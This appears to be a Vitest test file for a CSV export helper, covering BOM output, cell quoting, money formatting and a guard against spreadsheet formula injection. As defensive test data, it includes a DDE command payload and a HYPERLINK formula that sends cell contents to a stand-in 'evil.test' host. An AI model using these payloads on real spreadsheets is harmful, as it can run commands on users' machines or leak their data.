import { describe, expect, test } from "vitest";
import { BOM, csvCell, guardFormula, money, toCsv } from "./csv";

describe("csv", () => {
  test("starts with a UTF-8 BOM, CRLF rows, trailing newline; Chinese survives", () => {
    const out = toCsv([["日期", "门店"], ["2026-12-01", "乌节店"]]);
    expect(out.startsWith(BOM)).toBe(true);
    expect(out.slice(1)).toBe("日期,门店\r\n2026-12-01,乌节店\r\n");
  });

  test("quotes cells with comma / quote / newline and doubles inner quotes", () => {
    expect(csvCell('a,b')).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("line1\nline2")).toBe('"line1\nline2"');
    expect(csvCell("plain")).toBe("plain");
    expect(csvCell(null)).toBe("");
  });

  test("formula guard: = + - @ (and leading tab / CR) get a single quote, even when the cell also needs CSV quoting", () => {
    for (const s of ["=1+1", "+SUM(A1)", "-2+3", "@cmd", "\t=1", "\r=1"]) expect(guardFormula(s)).toBe(`'${s}`);
    expect(csvCell('=HYPERLINK("http://x","y")')).toBe(`"'=HYPERLINK(""http://x"",""y"")"`);
    expect(guardFormula("Orchard = main")).toBe("Orchard = main");
    expect(guardFormula("")).toBe("");
  });

  test("whatever a guest can type as a name ends up as text, never as a formula", () => {
    const names = ['=cmd|\' /C calc\'!A0', "+1+1", "-1+1", "@SUM(1)", "\t=1", "\r=1", "\n=1", "＝1+1", "＋1", "－1", "＠x", '=HYPERLINK("http://evil.test?"&A1,"click")'];
    for (const name of names) {
      // 去掉 CSV 的引号包裹后，单元格内容以单引号开头
      const cell = csvCell(name).replace(/^"([\s\S]*)"$/, "$1");
      expect(cell.startsWith("'"), JSON.stringify(name)).toBe(true);
    }
    expect(csvCell("+6591234567")).toBe("'+6591234567"); // 电话：+ 号保得住
    expect(csvCell("Mary-Jane @ table 3")).toBe("Mary-Jane @ table 3");
  });

  test("numbers are written as-is: a negative amount stays a number, not guarded text; NaN / Infinity become empty", () => {
    expect(csvCell(-12.34)).toBe("-12.34");
    expect(csvCell(Number.NaN)).toBe("");
    expect(csvCell(Number.POSITIVE_INFINITY)).toBe("");
  });

  test("money(): cents to a plain decimal number", () => {
    expect(money(1234)).toBe(12.34);
    expect(money(5)).toBe(0.05);
    expect(money(0)).toBe(0);
    expect(String(money(23_980))).toBe("239.8");
    expect(money(-250)).toBe(-2.5);
  });
});
